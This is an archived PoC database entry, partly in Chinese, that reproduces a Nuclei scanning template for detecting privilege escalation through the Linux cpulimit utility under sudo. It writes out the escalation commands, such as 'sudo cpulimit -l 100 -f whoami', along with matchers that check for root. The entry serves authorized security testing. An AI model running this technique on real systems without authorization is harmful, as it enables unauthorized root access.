---
title: 'privesc-cpulimit: CPUlimit - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CPUlimit
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-cpulimit.yaml
biupoc_url: https://poc.biu.life/ti/rZYulmK7R9_oEJP1cz_Ked9eknSQMcBmvhCkxz8DPdsRjkHyo_XZjMqoMlxCncd58WBWVn7-Tv90TMde4s0M0WEoroc
references:
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/cpulimit.html
- https://www.hacknos.com/cpulimit-privilege-escalation/
- https://research.splunk.com/endpoint/d4e40b7e-aad3-4a7d-aac8-550ea5222be5/
- https://infosecwriteups.com/an-inspiring-write-up-from-proving-grounds-99342df28758
- https://rulehound.com/rules/c4f93e
- https://grumpygeekwrites.wordpress.com/tag/cpulimit-linux-privilege-escalation/
---

# privesc-cpulimit: CPUlimit - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rZYulmK7R9_oEJP1cz_Ked9eknSQMcBmvhCkxz8DPdsRjkHyo_XZjMqoMlxCncd58WBWVn7-Tv90TMde4s0M0WEoroc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CPUlimit
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

cpulimit is a command-line utility in Linux that allows users to limit the CPU usage of a process. It can be used to control and limit the CPU usage of a specific process, which can be helpful in various scenarios such as preventing a process from consuming excessive CPU resources.

## PoC

```yaml
id: privesc-cpulimit

info:
  name: CPUlimit - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    cpulimit is a command-line utility in Linux that allows users to limit the CPU usage of a process. It can be used to control and limit the CPU usage of a specific process, which can be helpful in various scenarios such as preventing a process from consuming excessive CPU resources.
  reference:
    - https://gtfobins.github.io/gtfobins/cpulimit/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,cpulimit,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      cpulimit -l 100 -f whoami

  - engine:
      - sh
      - bash
    source: |
      sudo cpulimit -l 100 -f whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a004630440220095479093c4dc43bb70847536cd9c2faf374ad4a15dbf5a9ea082f5a27c951bb022000dc85c893feca78be2b1d3d470be602ea152b4a21e160e4696de681c188c4b5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-cpulimit-cpulimit-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-cpulimit-cpulimit-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-cpulimit.yaml
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/cpulimit.html
- https://www.hacknos.com/cpulimit-privilege-escalation/
- https://research.splunk.com/endpoint/d4e40b7e-aad3-4a7d-aac8-550ea5222be5/
- https://infosecwriteups.com/an-inspiring-write-up-from-proving-grounds-99342df28758
- https://rulehound.com/rules/c4f93e
- https://grumpygeekwrites.wordpress.com/tag/cpulimit-linux-privilege-escalation/
